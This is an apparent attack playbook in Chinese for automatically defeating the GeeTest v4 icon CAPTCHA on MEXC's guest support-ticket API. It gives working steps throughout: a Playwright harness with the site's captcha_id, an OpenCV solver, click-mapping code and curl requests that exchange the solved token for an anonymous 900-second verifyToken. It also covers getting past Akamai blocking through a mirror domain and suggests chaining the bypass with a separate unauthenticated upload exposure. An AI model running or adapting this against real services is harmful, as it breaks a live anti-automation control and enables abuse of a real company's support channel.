# MEXC 访客工单 GeeTest v4 icon 人机门全自动绕过 → 匿名签发 GV verifyToken

## 一句话结论

MEXC 客服访客工单链（`/api/customer/ticket/guest/ticket/*`）的人机门是 GeeTest v4 **icon 点选**。
本地 harness 加载真 `gt4.js` + 纯 cv2 形状匹配（不用打码 API、不用模型、不用目标账号），可稳定让 geetest 自家
`/verify` 回 `result=success` 并产出完整四元组；该四元组被换票接口直接接受，签发 900 秒的访客票据
（`captchaState:true`）。人机门对匿名自动化完全失效。

## 前置条件（缺一易假阴性）

1. **出网**：能直连 `static.geetest.com` 与 `gcaptcha4.geetest.com`。
   判据：`curl --noproxy '*' -s -o /dev/null -w '%{http_code}' https://static.geetest.com/v4/gt4.js` → `200`。
2. **浏览器**：Playwright + Chromium（xvfb 或 headless 均可，本环境用 xvfb headful 更稳）。
   - 启动时 env **去掉所有 `*proxy*` 变量**（否则 `route.fetch` 走代理 → 大量 `ERR_CONNECTION_CLOSED`）；
   - args 必带 `--no-sandbox` 与
     `--host-resolver-rules=MAP gcaptcha4.geetest.com 104.17.6.193, MAP static.geetest.com 104.17.6.193`
     —— **强制 IPv4**，否则 IPv6 优先会让 `/load` 长时间挂死（本环境踩过）。
3. **captcha_id**：`a563fcff60a7c7dce79b3fd5dba4316c`（`product:'bind'`, `language:'en'`，站点级公开值，从前端 `initGeetest4()` 取）。
4. **业务入口**：`https://www.mexc.co`。
   `www.mexc.com` 对本出口整站 Akamai 403（`edgesuite Access Denied`），`.co` 为同后端镜像，两条链路一致。
5. 一个自控一次性邮箱（maildrop 类）+ python `opencv-python` / `numpy`。
6. 落盘可复用：harness 公共模块与 SDK 磁盘缓存（`gt4.js` / `gcaptcha4.js`）直接整套拷来用，不必重下。

## 步骤 1 · harness（对业务站零真实请求）

导航到 `https://<业务域>/harness`（必然不存在的路径），用 `ctx.route("**/*")` 本地返回下面这份 HTML，
并**逐条记录业务域命中**（`bd_hits`）用于自证零泄漏：

```html
<!doctype html><html lang="en"><head><meta charset="utf-8"><title>harness-local</title>
<script src="https://static.geetest.com/v4/gt4.js"></script>
<style>body{margin:0;background:#fff}#cap{position:absolute;left:20px;top:20px}</style>
</head><body><div id="cap"></div>
<script>
initGeetest4({captchaId:'a563fcff60a7c7dce79b3fd5dba4316c', product:'bind', language:'en'}, function(cap){
  window.__cap = cap; cap.appendTo('#cap');
  cap.onSuccess(function(){ window.__validate = cap.getValidate(); });
  setTimeout(function(){ cap.showBox(); }, 400);
});
</script></body></html>
```

路由策略：
- `https://<业务域>/**` → 导航请求返回上面 HTML（200 `text/html`），其余回 404；**计数**。
- `static.geetest.com` / `static.geevisit.com` → 磁盘缓存优先（`sha1(url).bin` + meta），miss 则 fetch 重试 3 次（1/2/4s 退避）。
- `gcaptcha4.geetest.com` / `gcaptcha4.geevisit.com` / `gcaptcha4.gsensebot.com` → `route.continue_()`（真请求）。
- 其余 → `route.abort()`。

判据：本轮 `bd_hits` 只应出现 `/harness` 这一条；出现别的即说明业务站真实流量泄漏。

## 步骤 2 · 取新鲜 lot

```
GET https://gcaptcha4.geetest.com/load?callback=geetest_<13位ms>&captcha_id=<CAP>&challenge=<uuid>&client_type=web&lang=en
```

- 回包 `data.captcha_type == "icon"` → 走本打法；
- 页面出现 `.geetest_bg`（natural 300×200）与 3 个 `.geetest_ques_tips img`（`ques` 数组顺序 = 点击顺序，不可打乱）。

## 步骤 3 · 视觉求解（cv2，无模型）

1. 下载 bg（jpg 300×200）与 q0/q1/q2（png RGBA 128×128）。
2. 对 bg 求 5 张归一化特征图：
   - HSV 的 `S`；
   - `|S - blur41(S)|`；
   - Lab chroma 全局离群；
   - Lab chroma 局部离群；
   - `Lab` 与 `medianBlur(31)` 差分。
3. 对每张 q 的 `alpha>40` 掩码，在每张特征图上做
   `matchTemplate(TM_CCOEFF_NORMED)`，尺度 0.30~0.75、角度 0~350°；取位置聚类 top-8。
4. 三图标联合指派：任意两两距离 `>=22px`、三点三角面积 `>=600`、分数取最高可行组合。

本实例 lot `2847793a…`：`scores 0.819 / 0.713 / 0.559`，mean `0.697`，两两距离 `80.8 / 166 / 85.9` → `passes_geom=true`。
离线复跑存档 lot 得 `(253,123)/(204,54)/(45,55)`，分数 `0.627/0.834/0.687`，与饱和度离群连通域吻合（阳性对照）。

**不合格就换 lot，不要在同一个 lot 上硬投**（一个 lot 只有一次 verify 机会）。

## 步骤 4 · 点击映射（最容易翻车）

```python
rct = page.evaluate("""() => { const r=document.querySelector('.geetest_bg').getBoundingClientRect();
  return {x:r.x,y:r.y,w:r.width,h:r.height}; }""")
sx, sy = rct["w"]/300.0, rct["h"]/200.0     # 实测 ≈ (0.9557, 0.9561)，两方向分别算
screen = [(rct["x"]+px*sx, rct["y"]+py*sy) for px,py in pts]
```

- 不要用 CSS width 假设、不要掺 `devicePixelRatio`；用 rect/natural 两方向比值。
- 每点：`move(x-28,y-21)` → `move(x,y)` → `down` → 60ms → `up` → 等 ~460ms。
- 每点后读可见 `.geetest_square_mark` 数量，应为 **1 → 2 → 3**。停在 1/2 说明坐标落偏。
- 三点齐后 `.geetest_submit_tips`（OK）的 `pointer-events` 由 `none` 变 `auto`，这时才用鼠标 move→down→up 点它。

## 步骤 5 · /verify 判据（唯一的成立凭证）

SDK 自己会发：

```
GET https://gcaptcha4.geetest.com/verify?callback=geetest_<ms>&captcha_id=<CAP>&client_type=web
    &lot_number=<32hex>&payload=<b64url>&process_token=<64hex>&payload_protocol=1&pt=1&w=<长hex>
```

成立必须同时满足（`page.on("response")` 截 JSONP）：

- 外层 `status:"success"`
- `data.result:"success"` 且 `data.fail_count:0`
- `data.seccode` 含 `captcha_id / lot_number / pass_token / gen_time(10位秒) / captcha_output(~492字符 b64)`
- `cap.getValidate()` 返回同一组值

**证伪条件**：/verify 不回 `result=success`，或该四元组投换票端点回 `captchaState:false` / 错误码。

## 步骤 6 · 业务链：自助发码 → 换票据

```bash
# ① 自助验证码邮件（自控一次性邮箱）
curl -sS -X POST 'https://www.mexc.co/api/customer/ticket/guest/ticket/send' \
  -H 'Content-Type: application/json' \
  -d '{"email":"<自控邮箱>"}'
# → 200 {"code":0,"msg":"success"}；邮箱收到 "Verification Code: <6位>"

# ② 四元组换访客票据（captchaToken = "geetest " + base64(json 四字段)）
curl -sS -X POST 'https://www.mexc.co/api/customer/ticket/guest/ticket/token' \
  -H 'Content-Type: application/json' \
  -d '{"email":"<自控邮箱>",
       "captchaToken":"geetest <b64({\"captchaOutput\":...,\"genTime\":...,\"lotNumber\":...,\"passToken\":...})>",
       "emailCode":"<6位>"}'
```

成立回包：

```json
{"code":0,"msg":"success","data":{"verifyToken":"GV...<REDACTED>","expiresIn":900,"captchaState":true}}
```

`verifyToken` 以 `GV` 开头、`expiresIn=900`、`captchaState=true` 三者齐 → 人机门失效，匿名程序化取得访客工单身份。

## 失败模式对照表

| 现象 | 原因 | 处置 |
|---|---|---|
| `/load` 挂死不回 / 页面一直空 | 浏览器继承了系统代理，或 IPv6 优先 | 清空 env 里所有 `*proxy*`；加 `--host-resolver-rules` 钉 IPv4 |
| SDK 资源 200 但一片 `ERR_CONNECTION_CLOSED` | `route.fetch` 走代理 | 同上，另加重试退避 |
| `.geetest_square_mark` 停在 0/1 | rect 或缩放算错（页面 zoom、响应式） | 重取 `getBoundingClientRect`，双方向分别除 300/200 |
| marks=3 但 OK 不可点 / 18s 内无 /verify | SDK 客户端几何前置门（三点近共线会被拦） | 属客户端负控，不是服务端拒绝 → 换 lot / 换解点 |
| /verify 回 `result=fail` | 坐标错或 ques 顺序错 | 丢弃该 lot，重新 `/load`，不要在同一 lot 重试 |
| 换票回 `captchaState:false` | 四元组过期 / `captchaToken` 拼装错（漏 `geetest ` 前缀或非 b64 四字段）/ emailCode 过期 | 现取现投；核对字段名与 base64 |
| 业务一律 403 `edgesuite Access Denied` | 打的是 `www.mexc.com`，Akamai 对本出口整站拦 | 换同后端镜像 `www.mexc.co` |

## 边界与合规

- 一个 lot 只允许一次 `/verify`；四元组 TTL 很短，必须现取现投。
- 只对**自控一次性邮箱**发码，勿对真实用户邮箱触发。
- 本能力与业务站边缘策略解耦，只剩「一个能落到应用层的出口」这一个约束。
- 同类通用题解器（SAM 零样本分割 + 形状匹配）见知识库 `geetest-v4-icon-captcha-sam-shape-match-auto-verify`（kb 8529）；
  本文是纯 cv2 特征图路线，不依赖 onnxruntime，可作为轻量替代。
- 同产品另一条独立敞口（访客附件上传/预签名下载未鉴权）见 kb 14968，可与之组合。